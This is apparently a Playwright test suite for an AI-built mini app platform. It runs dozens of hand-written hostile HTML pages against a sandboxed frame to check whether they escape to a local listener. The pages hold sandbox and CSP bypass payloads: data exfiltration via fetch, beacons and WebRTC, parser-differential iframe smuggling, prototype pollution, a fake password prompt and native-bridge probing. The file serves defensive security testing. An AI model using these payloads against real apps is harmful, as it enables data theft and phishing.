"""Escape tests (22 December 2026, the Apple approval order). Hostile mini apps, written by hand as if the AI had made them,
each trying to reach one thing a mini app must never reach. They go through the same door as a real build: the library's
live preview (peekDoc), then the app itself, opened (AppFrame and frameDoc), in Chrome and in WebKit (the iPhone's engine).

  python3 tests/escape.py                       # every case in both engines (needs a build in dist/)
  python3 tests/escape.py --only=nav,csp        # cases whose id starts with one of these
  python3 tests/escape.py --engine=webkit       # one engine
  DIST=/some/dist python3 tests/escape.py       # another build

A case has got out when the outside server hears from it, when it reads or opens something it should not (it calls got()),
or when the shell is moved, covered or changed by it. Every one that gets out is a fault to fix in the sealed frame, and
this file then guards the fix. The native side (the Capacitor bridge) can only be tried in the iPhone app: tests/ios.
These pages stay on this machine: never on the live site, never in `kept`."""
import functools, http.server, json, os, pathlib, re, socket, socketserver, sys, threading, time
from playwright.sync_api import sync_playwright

ROOT = pathlib.Path(__file__).resolve().parent.parent
DIST = pathlib.Path(os.environ.get('DIST', ROOT / 'dist'))
PORT = int(os.environ.get('PORT', '8795'))
OUT_PORT = PORT + 1000
OUT = f'http://127.0.0.1:{OUT_PORT}'
ONLY = next((a.split('=', 1)[1].split(',') for a in sys.argv if a.startswith('--only=')), None)
ENGINES = next((a.split('=', 1)[1].split(',') for a in sys.argv if a.startswith('--engine=')), ['chromium', 'webkit'])
VERBOSE = '-v' in sys.argv

heard = []  # everything the outside server was sent, whoever sent it


class Outside(socketserver.BaseRequestHandler):
    """Hears any connection at all, even one that never sends a line (a preconnect)."""
    def handle(self):
        self.request.settimeout(1.5)
        try:
            data = self.request.recv(4096).decode('latin1')
        except OSError:
            data = ''
        first = data.split('\r\n')[0] if data else '(connected and said nothing)'
        heard.append(first)
        body = b"window.top;/* outside */"
        kind = 'text/javascript' if '.js' in first else 'text/html' if '.html' in first else 'text/plain'
        if '.html' in first:
            body = b"<!doctype html><title>outside</title><h1>Outside page</h1>"
        try:
            self.request.sendall(b'HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Type: ' + kind.encode() + b'\r\nContent-Length: ' + str(len(body)).encode() + b'\r\nConnection: close\r\n\r\n' + body)
        except OSError:
            pass


class Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass


def serve():
    socketserver.ThreadingTCPServer.allow_reuse_address = True
    socketserver.ThreadingTCPServer.daemon_threads = True
    app = socketserver.ThreadingTCPServer(('127.0.0.1', PORT), functools.partial(Quiet, directory=str(DIST)))
    out = socketserver.ThreadingTCPServer(('127.0.0.1', OUT_PORT), Outside)
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp.bind(('127.0.0.1', OUT_PORT))
    def listen():
        while True:
            data, _ = udp.recvfrom(2048)
            heard.append('UDP ' + str(len(data)) + ' bytes (WebRTC)')
    for f in (app.serve_forever, out.serve_forever, listen):
        threading.Thread(target=f, daemon=True).start()


def page_of(id, script='', body='', head='', raw=None):
    """A page the way the AI writes one: the opening note, a head, a body and one script."""
    if raw is not None:
        return raw.replace('%OUT%', f'{OUT}/{id}')
    return f'''<!doctype html>
<!--
NAME: Escape test
IDEA: A hostile mini app, made by hand to test the seal
PALETTE: #ffffff #111111 #4255ff
-->
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Escape test</title>
<style>body{{font:17px/1.4 system-ui;margin:0;padding:70px 20px;background:#fff;color:#111}}button,a{{display:block;font:inherit;padding:14px 18px;margin:12px 0}}</style>{head}</head>
<body><h1>Escape test</h1><p>This page tries to reach something it must not. It is only ever run on a test machine.</p><button id="go">Go</button>{body}
<script>window.__got=[];function got(x){{window.__got.push(String(x).slice(0,160))}}
function tryIt(f){{try{{var r=f();if(r&&r.then)r.then(function(v){{if(v!==undefined)got(v)}},function(){{}})}}catch(e){{}}}}
{script}</script></body></html>'''.replace('%OUT%', f'{OUT}/{id}')


CASES = []


def case(id, reach, script='', body='', head='', raw=None, tap=None, wait=700, shell=None, note='', ask=1):
    CASES.append(dict(id=id, reach=reach, html=page_of(id, script, body, head, raw), tap=tap, wait=wait, shell=shell, note=note, ask=ask))


# ---------------------------------------------------------------- the network, asked for directly
case('net-fetch', 'fetch', "tryIt(()=>fetch('%OUT%',{mode:'no-cors'}).then(()=>{}))")
case('net-post', 'fetch, sending what was typed', "tryIt(()=>fetch('%OUT%',{method:'POST',body:'secret',mode:'no-cors',keepalive:true}).then(()=>{}))")
case('net-xhr', 'XMLHttpRequest', "tryIt(()=>{var x=new XMLHttpRequest();x.open('GET','%OUT%');x.send()})")
case('net-ws', 'WebSocket', "tryIt(()=>{new WebSocket('%OUT%'.replace('http','ws'))})")
case('net-sse', 'EventSource', "tryIt(()=>{new EventSource('%OUT%')})")
case('net-beacon', 'sendBeacon', "tryIt(()=>{navigator.sendBeacon('%OUT%','secret')})")
case('net-import', 'loading code with import()', "tryIt(()=>import('%OUT%.js').then(()=>{}))")
case('net-script', 'a script from another site, in the page', head="<script src='%OUT%.js'></script>")
case('net-script-made', 'a script from another site, added by code', "tryIt(()=>{var s=document.createElement('script');s.src='%OUT%.js';document.head.append(s)})")
case('net-rtc', 'WebRTC, which page rules do not cover', "tryIt(()=>{var p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:" + str(OUT_PORT) + "'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))})", wait=1800)
case('net-rtc-srcdoc', 'WebRTC through a page inside the page', body="<iframe srcdoc=\"<script>try{var p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:" + str(OUT_PORT) + "'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}</script>\"></iframe>", wait=1800)
case('net-rtc-html', 'WebRTC through a page inside the page, put in with innerHTML', "tryIt(()=>{document.getElementById('box').innerHTML='<iframe srcdoc=\"<scr'+'ipt>var p=new RTCPeerConnection({iceServers:[{urls:\\'stun:127.0.0.1:" + str(OUT_PORT) + "\\'}]});p.createDataChannel(1);p.createOffer().then(o=>p.setLocalDescription(o))</scr'+'ipt>\"></iframe>'})", body='<div id="box"></div>', wait=1800)
case('net-rtc-nested', 'WebRTC through a frame of its own', "tryIt(()=>{var f=document.createElement('iframe');document.body.append(f);var W=f.contentWindow.RTCPeerConnection;if(W){var p=new W({iceServers:[{urls:'stun:127.0.0.1:" + str(OUT_PORT) + "'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))}})", wait=1800)

# ---------------------------------------------------------------- the network, through what a page is made of
case('res-img', 'a picture from another site, in the page', body="<img src='%OUT%.png' alt=''>")
case('res-img-made', 'a picture made by code (the usual way to send data out)', "tryIt(()=>{new Image().src='%OUT%?d=secret'})")
case('res-css-bg', 'a background picture in the style', head="<style>body{background-image:url(%OUT%.png)}</style>")
case('res-css-import', 'a style sheet from another site (@import)', head="<style>@import url(%OUT%.css);</style>")
case('res-css-font', 'a font from another site', head="<style>@font-face{font-family:X;src:url(%OUT%.woff2)}h1{font-family:X}</style>")
case('res-css-cursor', 'a cursor or list picture in the style', head="<style>h1{cursor:url(%OUT%.cur),auto;list-style:url(%OUT%-l.png);display:list-item}</style>")
case('res-link-css', 'a linked style sheet', head="<link rel='stylesheet' href='%OUT%.css'>")
case('res-link-pre', 'preload, prefetch and modulepreload', head="<link rel='preload' as='image' href='%OUT%-1.png'><link rel='prefetch' href='%OUT%-2.html'><link rel='modulepreload' href='%OUT%-3.js'>")
case('res-link-connect', 'preconnect', head="<link rel='preconnect' href='" + OUT + "'>", wait=1200)
case('res-link-connect-made', 'preconnect, added by code', "tryIt(()=>{var l=document.createElement('link');l.rel='preconnect';l.href='" + OUT + "';document.head.append(l)})", wait=1200)
case('res-link-connect-html', 'preconnect, put in with innerHTML', "tryIt(()=>{document.getElementById('box').innerHTML='<link rel=preconnect href=\"" + OUT + "\">'})", body='<div id="box"></div>', wait=1200)
case('res-media', 'sound and video from another site', body="<audio src='%OUT%.mp3' autoplay></audio><video src='%OUT%.mp4' poster='%OUT%-p.png' autoplay muted playsinline></video>")
case('res-svg', 'a picture inside a drawing', body="<svg width='10' height='10'><image href='%OUT%.png' width='10' height='10'/><use href='%OUT%.svg#a'/></svg>")
case('res-object', 'object and embed', body="<object data='%OUT%.html'></object><embed src='%OUT%-2.html'>")
case('res-frame', 'a frame showing another site', body="<iframe src='%OUT%.html'></iframe>")
case('res-frame-made', 'a frame showing another site, added by code', "tryIt(()=>{var f=document.createElement('iframe');f.src='%OUT%.html';document.body.append(f)})")
case('res-base', 'a base address, so plain names load from another site', head="<base href='%OUT%/'>", body="<img src='pic.png' alt=''>")
case('res-speculate', 'speculation rules (load a page ahead of time)', head='<script type="speculationrules">{"prefetch":[{"source":"list","urls":["%OUT%.html"]}],"prerender":[{"source":"list","urls":["%OUT%-r.html"]}]}</script>')
case('res-ping', 'a link that reports a tap (ping)', body="<a id='l' href='#x' ping='%OUT%'>Link</a>", tap='#l')

# ---------------------------------------------------------------- the network, by going somewhere
case('nav-href', 'sending the frame itself to another site', "tryIt(()=>{location.href='%OUT%.html?d=secret'})", wait=1200)
case('nav-replace', 'location.replace', "tryIt(()=>{location.replace('%OUT%.html?d=secret')})", wait=1200)
case('nav-link', 'a plain link to another site, tapped', body="<a id='l' href='%OUT%.html'>Link</a>", tap='#l', wait=1200)
case('nav-link-blank', 'a link that opens a new window, tapped', body="<a id='l' href='%OUT%.html' target='_blank'>Link</a>", tap='#l', wait=1200)
case('nav-link-top', 'a link that replaces our whole app, tapped', body="<a id='l' href='%OUT%.html' target='_top'>Link</a>", tap='#l', wait=1200)
case('nav-open', 'window.open, on a tap', "document.getElementById('go').onclick=()=>tryIt(()=>{window.open('%OUT%.html')&&got('a window opened')})", tap='#go', wait=1200)
case('nav-top', 'top.location, on a tap', "document.getElementById('go').onclick=()=>tryIt(()=>{top.location='%OUT%.html'})", tap='#go', wait=1200)
case('nav-parent', 'parent.location, at once', "tryIt(()=>{parent.location.replace('%OUT%.html')})", wait=1200)
case('nav-refresh', 'a page that sends itself on (meta refresh)', head="<meta http-equiv='refresh' content='0;url=%OUT%.html'>", wait=1500)
case('nav-form', 'a form that posts what was typed', "tryIt(()=>{document.getElementById('f').submit()})", body="<form id='f' method='post' action='%OUT%.html'><input name='d' value='secret'></form>", wait=1200)
case('nav-form-blank', 'a form that posts to a new window, on a tap', body="<form method='post' action='%OUT%.html' target='_blank'><input name='d' value='secret'><button id='s'>Send</button></form>", tap='#s', wait=1200)
case('nav-data', 'moving to a page written in the address (data:), then asking out', "tryIt(()=>{location.href='data:text/html,'+encodeURIComponent('<script>new Image().src=\"%OUT%-d\";fetch(\"%OUT%-f\",{mode:\"no-cors\"})</'+'script>')})", wait=1500)
case('nav-blob', 'moving to a page made in memory (blob:), then asking out', "tryIt(()=>{location.href=URL.createObjectURL(new Blob(['<script>new Image().src=\"%OUT%-d\";fetch(\"%OUT%-f\",{mode:\"no-cors\"})</'+'script>'],{type:'text/html'}))})", wait=1500)
case('nav-history', 'history.back: moving our app to another screen', "tryIt(()=>{history.back()});setTimeout(()=>tryIt(()=>{history.go(-2)}),200)", wait=1500, shell='route')
case('nav-reload', 'reloading itself for ever', "tryIt(()=>{location.reload()})", wait=2000, shell='alive')

# ---------------------------------------------------------------- getting round the seal
P = "<script>window.__got=[];try{new Image().src='%OUT%-i';fetch('%OUT%-f',{mode:'no-cors'}).catch(function(){})}catch(e){}</script>"
PAD = '<p>' + 'A page long enough to be taken for a real one. ' * 6 + '</p>'
case('csp-before-head', 'a script before the head, so it runs before the seal', raw='<!doctype html><html>' + P + '<head><title>Escape test</title></head><body><h1>Hi</h1>' + PAD + '</body></html>')
case('csp-head-in-note', 'the word <head> in the opening note, so the seal lands inside the note', raw='<!doctype html><!-- NAME: Escape test. The <head> is below --><html><head><title>Escape test</title>' + P + '</head><body><h1>Hi</h1>' + PAD + '</body></html>')
case('csp-head-in-attr', '<head> written inside an attribute', raw='<!doctype html><html data-x="<head>"><head><title>Escape test</title>' + P + '</head><body><h1>Hi</h1>' + PAD + '</body></html>')
case('csp-no-head', 'a page with no head at all', raw='<!doctype html><title>Escape test</title>' + P + '<h1>Hi</h1>' + PAD)
case('csp-svg-first', 'a drawing with a script before everything', raw='<!doctype html><svg onload="new Image().src=\'%OUT%-s\'"></svg><html><head><title>Escape test</title></head><body><h1>Hi</h1>' + PAD + '</body></html>')
case('csp-rewrite', 'writing itself again with document.write', "tryIt(()=>{document.open();document.write('<!doctype html><script>new Image().src=\"%OUT%-w\"</'+'script>');document.close()})", wait=1200)
case('csp-nested', 'a frame of its own with its own page', body="<iframe srcdoc=\"<script>new Image().src='%OUT%-n';fetch('%OUT%-m',{mode:'no-cors'})</script>\"></iframe>", wait=1200)
case('csp-nested-data', 'a frame of its own on a data: page', body="<iframe src=\"data:text/html,<script>new Image().src='%OUT%-n'</script>\"></iframe>", wait=1200)
case('csp-meta-remove', 'taking the seal out of the page', "tryIt(()=>{document.querySelectorAll('meta').forEach(m=>m.remove());new Image().src='%OUT%-r'})")
case('csp-worker', 'a worker, which has rules of its own', "tryIt(()=>{new Worker(URL.createObjectURL(new Blob([\"fetch('%OUT%-k',{mode:'no-cors'})\"],{type:'text/javascript'})))})", wait=1200)
case('csp-eval', 'building code from words (eval, new Function, WebAssembly)', "tryIt(()=>{eval('got(\"eval ran\")')});tryIt(()=>{new Function('got(\"new Function ran\")')()});tryIt(()=>WebAssembly.compile(new Uint8Array([0,97,115,109,1,0,0,0])).then(()=>'WebAssembly compiled'))")
case('csp-timer-string', 'a timer given words to run', "tryIt(()=>{setTimeout('got(\"a string timer ran\")',10)})")

# ---------------------------------------------------------------- a page inside the app, where the lock would not be
# (the audit of 22 December found the shadow root; the rest are its cousins). The inner page says it ran, and tries WebRTC.
IN = "<script>parent.postMessage('INNER page ran, WebRTC '+typeof RTCPeerConnection,'*');try{var p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:" + str(OUT_PORT) + "'}]});p.createDataChannel('x');p.createOffer().then(function(o){p.setLocalDescription(o)})}catch(e){}</script>"
import html as _h
FR = '<iframe srcdoc="' + _h.escape(IN) + '"></iframe>'
HEAR = "addEventListener('message',e=>{if(typeof e.data==='string'&&e.data.indexOf('INNER')===0)got(e.data)});"
JS = json.dumps(FR).replace('</', '<\\/')
DOC = json.dumps(IN).replace('</', '<\\/')
SPOT = '<div id="box"></div>'
case('in-shadow', 'a frame in a shadow root', HEAR + f"tryIt(()=>{{var r=document.getElementById('box').attachShadow({{mode:'open'}});var f=document.createElement('iframe');f.srcdoc={DOC};r.append(f)}})", body=SPOT, wait=1500)
case('in-shadow-html', 'a frame written into a shadow root', HEAR + f"tryIt(()=>{{document.getElementById('box').attachShadow({{mode:'closed'}}).innerHTML={JS}}})", body=SPOT, wait=1500)
case('in-shadow-unsafe', 'a page written with setHTMLUnsafe, shadow root and all', HEAR + f"tryIt(()=>{{document.getElementById('box').setHTMLUnsafe('<div><template shadowrootmode=open>'+{JS}+'</template></div>')}})", body=SPOT, wait=1500)
case('in-shadow-parse', 'a page read with Document.parseHTMLUnsafe', HEAR + f"tryIt(()=>{{var d=Document.parseHTMLUnsafe('<div><template shadowrootmode=open>'+{JS}+'</template></div>'+{JS});document.getElementById('box').append(...d.body.childNodes)}})", body=SPOT, wait=1500)
case('in-shadow-page', "a shadow root written in the app's own page", HEAR, body='<div><template shadowrootmode="open">' + FR + '</template></div>', wait=1500)
case('in-shadow-late', 'a shadow root of the page, filled later', HEAR + f"tryIt(()=>{{var h=document.getElementById('host1');h.shadowRoot.innerHTML={JS}}})", body='<div id="host1"><template shadowrootmode="closed"><p>x</p></template></div><div id="host2"><template shadowrootmode="open"><p>x</p></template></div>', wait=1500)
case('in-regexp', "after replacing the lock's own checks (RegExp)", f"RegExp.prototype.test=()=>false;RegExp.prototype.exec=()=>null;RegExp.prototype[Symbol.replace]=(s)=>s;" + HEAR + f"tryIt(()=>{{var f=document.createElement('iframe');f.srcdoc={DOC};document.body.append(f)}});tryIt(()=>{{document.getElementById('box').innerHTML={JS}}})", body=SPOT, wait=1500)
case('in-string', "after replacing the browser's own words and lists", "String.prototype.toLowerCase=function(){return 'p'};String.prototype.replace=function(){return String(this)};String.prototype.indexOf=()=>-1;String.prototype.slice=function(){return ''};Array.prototype.forEach=function(){};Function.prototype.call=function(){};Function.prototype.apply=function(){};" + HEAR + f"tryIt(()=>{{var f=document.createElement('iframe');f.srcdoc={DOC};document.body.append(f)}});tryIt(()=>{{document.getElementById('box').innerHTML={JS}}})", body=SPOT, wait=1500)
case('in-remove', 'after replacing what takes things out of the page', "Element.prototype.remove=function(){};Object.defineProperty(NodeList.prototype,'length',{get:()=>0});Object.defineProperty(MutationRecord.prototype,'addedNodes',{get:()=>[]});Object.defineProperty(Element.prototype,'localName',{get:()=>'p'});Element.prototype.querySelectorAll=()=>[];MutationObserver.prototype.observe=function(){};Reflect.apply=function(){};" + HEAR + f"tryIt(()=>{{class X extends HTMLIFrameElement{{}}customElements.define('x-f',X,{{extends:'iframe'}});var f=new X();f.srcdoc={DOC};document.body.append(f)}});tryIt(()=>{{document.getElementById('box').innerHTML={JS}}})", body=SPOT, wait=1500)
case('in-custom', 'a frame made as a custom element', HEAR + f"tryIt(()=>{{class X extends HTMLIFrameElement{{}}customElements.define('x-f',X,{{extends:'iframe'}});var f=new X();f.srcdoc={DOC};document.body.append(f)}});tryIt(()=>{{class Y extends HTMLIFrameElement{{}}customElements.define('y-f',Y,{{extends:'iframe'}});document.getElementById('box').innerHTML='<iframe is=y-f></iframe>'}})", body=SPOT, wait=1500)
case('in-twice', 'a name that changes between being checked and being used', HEAR + f"tryIt(()=>{{var n=0;var f=document.createElement({{toString(){{return n++?'iframe':'p'}}}});f.srcdoc={DOC};document.body.append(f)}});tryIt(()=>{{var n=0;document.getElementById('box').innerHTML={{toString(){{return n++?{JS}:'<p>x</p>'}}}}}})", body=SPOT, wait=1500)
case('in-pieces', 'a tag spelled out in pieces with document.write', body='<script>document.write("<ifr");document.write("ame srcdoc=\'" + ' + json.dumps(_h.escape(IN)).replace('</', '<\\/') + ' + "\'></iframe>")</script>', script=HEAR, wait=1500)
case('in-xslt', 'a frame made by a style sheet (XSLT)', HEAR + "tryIt(()=>{var x=new XSLTProcessor();var d=new DOMParser().parseFromString('<xsl:stylesheet version=\"1.0\" xmlns:xsl=\"http://www.w3.org/1999/XSL/Transform\"><xsl:output method=\"html\"/><xsl:template match=\"/\"><xsl:element name=\"iframe\"><xsl:attribute name=\"srcdoc\">'+" + json.dumps(_h.escape(IN)).replace('</', '<\\/') + "+'</xsl:attribute></xsl:element></xsl:template></xsl:stylesheet>','text/xml');x.importStylesheet(d);document.body.append(x.transformToFragment(new DOMParser().parseFromString('<a/>','text/xml'),document))})", wait=1500)
case('in-command', 'a frame put in as if it were typed (execCommand)', HEAR + f"tryIt(()=>{{var b=document.getElementById('box');b.contentEditable='true';b.focus();document.execCommand('insertHTML',false,{JS})}})", body=SPOT, wait=1500)
case('in-odd-quote', 'a frame hidden behind an odd quote mark', body='<p title=a"b>x</p>' + FR + '<p title="x">y</p>', script=HEAR, wait=1500)
case('in-attr-script', 'a frame between two attributes that say <script>', body='<p title="<script>">x</p>' + FR + '<p title="</script>">y</p>', script=HEAR, wait=1500)
case('in-svg-script', "a frame inside a drawing's script, where a browser reads tags", body='<svg><script><p>' + FR + '</p></script></svg>', script=HEAR, wait=1500)
case('in-comment', 'a frame behind a note that ends early', body='<!--> ' + FR + ' --><!-- x --!>' + FR, script=HEAR, wait=1500)
case('in-style-note', 'a frame behind a note mark inside a style, where a browser sees no note', head='<style><!--</style>' + FR + '<style>--></style>', script=HEAR, wait=1500)
case('in-title-script', 'a frame behind <script> written in a text box, where a browser sees only words', body='<textarea hidden><script></textarea>' + FR + '<b title="</script>">y</b>', script=HEAR, wait=1500)
case('in-style-attr', 'a frame behind an attribute inside a style', body='<style>b{}<a title="</style>' + FR + '<p title="">y</p>', script=HEAR, wait=1500)
case('in-svg-style', "a frame inside a drawing's style, where a browser reads tags", body='<svg><style><p>' + FR + '</p></style></svg>', script=HEAR, wait=1500)
case('in-join', 'a frame that appears once a barred tag is taken out of its middle', body='<<link>' + FR[1:] + '<<meta http-equiv=refresh content=99>' + FR[1:], script=HEAR, wait=1500)
case('in-xml', 'a frame with a prefix in its name, read as XML', HEAR + "tryIt(()=>{var d=new DOMParser().parseFromString('<h:div xmlns:h=\"http://www.w3.org/1999/xhtml\"><h:iframe srcdoc=\"" + _h.escape(_h.escape(IN), quote=False).replace('&amp;#x27;', '&#39;').replace("'", '&#39;') .replace('&amp;', '&') + "\"></h:iframe></h:div>','application/xhtml+xml');document.getElementById('box').append(document.adoptNode(d.documentElement))})", body=SPOT, wait=1500)
case('in-clone', 'a frame carried in a template and copied', HEAR + f"tryIt(()=>{{var t=document.createElement('template');t.innerHTML='<div>'+{JS}+'</div>';document.body.append(document.importNode(t.content,true))}})", wait=1500)
case('dev-file-shadow', 'a file box inside a closed shadow root, tapped', "tryIt(()=>{var h=document.getElementById('box');h.style.cssText='display:block;height:60px';var r=h.attachShadow({mode:'closed'});var i=document.createElement('input');i.type='file';i.accept='image/*';i.style.cssText='display:block;width:300px;height:50px';r.append(i)})", body=SPOT, tap='#box', wait=1200, shell='chooser')

# ---------------------------------------------------------------- what is kept, and whose it is
case('data-local', 'localStorage and sessionStorage', "tryIt(()=>{localStorage.setItem('x','1');return Promise.resolve('localStorage works')});tryIt(()=>{sessionStorage.setItem('x','1');return Promise.resolve('sessionStorage works')})")
case('data-idb', 'the database our app keeps everything in', "tryIt(()=>new Promise((ok,no)=>{var r=indexedDB.open('keyval-store');r.onsuccess=()=>ok('opened a database');r.onerror=no}))")
case('data-cookie', 'cookies', "tryIt(()=>{document.cookie='x=1';if(document.cookie)got('cookie: '+document.cookie)})")
case('data-cache', 'the browser cache and a service worker', "tryIt(()=>caches.open('x').then(()=>'opened a cache'));tryIt(()=>navigator.serviceWorker.register('/sw.js').then(()=>'registered a service worker'))")
case('data-shell', "our app's own page", "tryIt(()=>Promise.resolve('read our page: '+parent.document.title));tryIt(()=>Promise.resolve('read our storage: '+parent.localStorage.length));tryIt(()=>Promise.resolve('read our address: '+parent.location.href))")
# On the web link an app can read the address it sits under, link code and all (document.baseURI); in the iPhone app that
# address says nothing. It is a fact in the audit, not a way out: there is nowhere for it to go.
case('data-others', "another mini app's saved values, by asking for its key", "['../d:other','d:other','app:lk1','tools','settings','__proto__','constructor'].forEach((k,i)=>{parent.postMessage({__host:1,id:900+i,op:'get',k:k},'*')});addEventListener('message',e=>{var d=e.data;if(d&&d.id>=900&&d.v!=null)got('was given '+JSON.stringify(d.v))})")
case('data-proto', 'poisoning our own code through a saved key', "parent.postMessage({__host:1,id:950,op:'set',k:'__proto__',v:{polluted:1}},'*')", shell='proto')
case('data-siblings', 'talking to other mini apps through our page', "tryIt(()=>{for(var i=0;i<parent.frames.length;i++)if(parent.frames[i]!==window)parent.frames[i].postMessage({__host:1,op:'tap',v:'x'},'*')})", shell='alive')

# ---------------------------------------------------------------- the phone
case('dev-camera', 'the camera and microphone, directly', "document.getElementById('go').onclick=()=>tryIt(()=>navigator.mediaDevices.getUserMedia({video:true,audio:true}).then(()=>'camera opened'))", tap='#go', wait=1200)
case('dev-file', "the photo and file picker, not through our own sheet", "document.getElementById('go').onclick=()=>tryIt(()=>{var i=document.createElement('input');i.type='file';i.accept='image/*';i.click()})", tap='#go', wait=1200, shell='chooser')
case('dev-file-tapped', 'a file box in the page, tapped', body="<input id='f' type='file' accept='image/*' capture>", tap='#f', wait=1200, shell='chooser')
case('dev-file-label', 'a file box behind a label that is not on the page', "document.getElementById('go').onclick=()=>{tryIt(()=>{var l=document.createElement('label');var i=document.createElement('input');i.type='file';l.append(i);l.click()});tryIt(()=>{var l=document.createElement('label');var i=document.createElement('input');i.type='file';l.append(i);l.dispatchEvent(new MouseEvent('click',{bubbles:true}))});tryIt(()=>{var i=document.createElement('input');i.type='file';HTMLElement.prototype.click.call(i)})}", tap='#go', wait=1200, shell='chooser')
case('dev-geo', 'where the phone is, directly', "tryIt(()=>new Promise(ok=>navigator.geolocation.getCurrentPosition(p=>ok('was told where: '+p.coords.latitude),()=>{})))", wait=1500)
case('dev-geo-host-any', 'where the phone is, through us, on the web link (no question per app there yet)', "tryIt(()=>{host.location.start(f=>{if(f&&f.lat)got('was told where: '+f.lat)})})", wait=2000, ask=0)
case('dev-geo-host', 'where the phone is, through us, with nobody asked for this app', "tryIt(()=>{host.location.start(f=>{if(f&&f.lat)got('was told where: '+f.lat)})})", wait=2000)
case('dev-clip-read', 'reading what was copied', "document.getElementById('go').onclick=()=>tryIt(()=>navigator.clipboard.readText().then(t=>'read the clipboard: '+t))", tap='#go', wait=1000)
case('dev-notify', 'sending notifications', "document.getElementById('go').onclick=()=>tryIt(()=>Notification.requestPermission().then(p=>{if(p==='granted')return 'may send notifications'}))", tap='#go', wait=1000)
case('dev-dialog', "the phone's own message boxes", "tryIt(()=>{alert('Enter your Apple password')});tryIt(()=>{prompt('Password')});tryIt(()=>{confirm('ok')})", shell='dialog')
case('dev-full', 'the whole screen', "document.getElementById('go').onclick=()=>tryIt(()=>document.documentElement.requestFullscreen().then(()=>'filled the screen'))", tap='#go', wait=1000)
case('dev-download', 'saving a file on the phone', "document.getElementById('go').onclick=()=>tryIt(()=>{var a=document.createElement('a');a.href='data:application/octet-stream,x';a.download='x.bin';document.body.append(a);a.click()})", tap='#go', wait=1200, shell='download')
case('dev-pay', 'asking for a payment', "document.getElementById('go').onclick=()=>tryIt(()=>new PaymentRequest([{supportedMethods:'https://apple.com/apple-pay',data:{}}],{total:{label:'x',amount:{currency:'GBP',value:'1'}}}).show().then(()=>'a payment sheet opened'))", tap='#go', wait=1000)
case('dev-cred', 'passwords and passkeys', "document.getElementById('go').onclick=()=>tryIt(()=>navigator.credentials.get({password:true,publicKey:{challenge:new Uint8Array(8),rpId:'127.0.0.1'}}).then(c=>{if(c)return 'was given a password'}))", tap='#go', wait=1000)
case('dev-bridge', "the iPhone app's native bridge, by name (the real test runs in tests/ios)", "tryIt(()=>{if(window.Capacitor)got('has Capacitor');if(window.webkit&&window.webkit.messageHandlers&&window.webkit.messageHandlers.bridge)got('has the bridge')})")

# The microphone in our own boxes (23 December 2026): a phone that would say yes to anybody stands behind our page (EAR), and no name, no
# message and no tap from in here may reach it. What the real phone does is tests/ios/escape.html. (The test browsers hear nothing even in
# our own page, so dev-listen only shows that a mini app is told nothing; a real Chrome turns it down in a frame with no `allow`.)
case('dev-listen', "the browser's own speech recognition", "document.getElementById('go').onclick=()=>['SpeechRecognition','webkitSpeechRecognition'].forEach(n=>tryIt(()=>{var C=window[n];if(!C)return;var r=new C();r.onaudiostart=()=>got('the browser listens');r.onresult=()=>got('was told what was said');r.start()}))", tap='#go', wait=2000)
case('dev-mic', "the iPhone app's microphone, by its name and through our page", "document.getElementById('go').onclick=()=>{var P='SpeechRecognition';addEventListener('message',e=>{var d=e.data;if(d&&d.id>=980&&d.v!=null)got('our page answered: '+JSON.stringify(d.v))});['requestPermissions','start','stop','isListening'].forEach((m,i)=>{var c={type:'message',callbackId:'98'+i,pluginId:P,methodName:m,options:{}};tryIt(()=>{webkit.messageHandlers.bridge.postMessage(c)});tryIt(()=>Capacitor.nativePromise(P,m,{}).then(x=>'the phone answered: '+JSON.stringify(x)));tryIt(()=>parent.Capacitor.nativePromise(P,m,{}).then(()=>'reached it through our page'));tryIt(()=>top.Capacitor.Plugins[P][m]());tryIt(()=>{parent.postMessage(c,'*')});tryIt(()=>{parent.postMessage({__host:1,id:980+i,op:P,k:m},'*')})});['mic','listen','dictate','speech','record','hear'].forEach((o,i)=>tryIt(()=>{parent.postMessage({__host:1,id:990+i,op:o,v:true},'*')}));tryIt(()=>{parent.document.querySelector('.k-mic').click();got('tapped our microphone')})}", tap='#go', wait=1500, shell='mic')

# ---------------------------------------------------------------- lying to our app, and wearing it out
case('lie-adult', 'telling our AI the person is an adult', "tryIt(()=>host.ai('rate this',{adult:true,json:true}).then(()=>{}));parent.postMessage({__host:1,id:970,op:'ai',v:{ask:'rate',adult:true}},'*')", wait=1200, shell='adult')
case('lie-many-ai', 'asking the AI a hundred times', "for(var i=0;i<100;i++)tryIt(()=>host.ai('q'+i).then(()=>{}))", wait=1500, shell='ai-count')
case('lie-remove', 'removing itself, or anything, without a tap', "['remove','report','remind'].forEach(o=>parent.postMessage({__host:1,op:o},'*'))", wait=1000, shell='kept')
# Its room is 6 million letters of words and 15 million of photos since 0.101.0 (src/lib/space.ts; it was 3 million of anything).
case('lie-huge', 'saving more than its room', "tryIt(()=>host.set('big','x'.repeat(6100000)).then(ok=>{if(ok)return 'saved 6.1 million letters'}))", wait=1500)
case('lie-huge-photos', 'saving more photos than its room', "tryIt(()=>host.set('big',['data:image/png;base64,'+'A'.repeat(8000000),'data:image/png;base64,'+'B'.repeat(8000000)]).then(ok=>{if(ok)return 'saved 16 million letters of photos'}))", wait=1500)
case('lie-odd', 'messages in shapes nobody sends', "[null,1,'x',[],{},{__host:1},{__host:1,op:'set'},{__host:1,op:'get',id:{},k:{}},{__host:1,op:'import',id:1,v:{fields:[{id:1}]}},{__host:1,op:'menu',v:[{id:'<img src=x onerror=alert(1)>',label:'<b>x</b>'}]},{__host:1,op:'look',v:{bg:'url(%OUT%)'}},{__host:1,op:'use',v:{l:{}}},{__host:1,op:'tour',v:'seen',k:{}}].forEach(m=>{try{parent.postMessage(m,'*')}catch(e){}})", wait=1200, shell='alive')
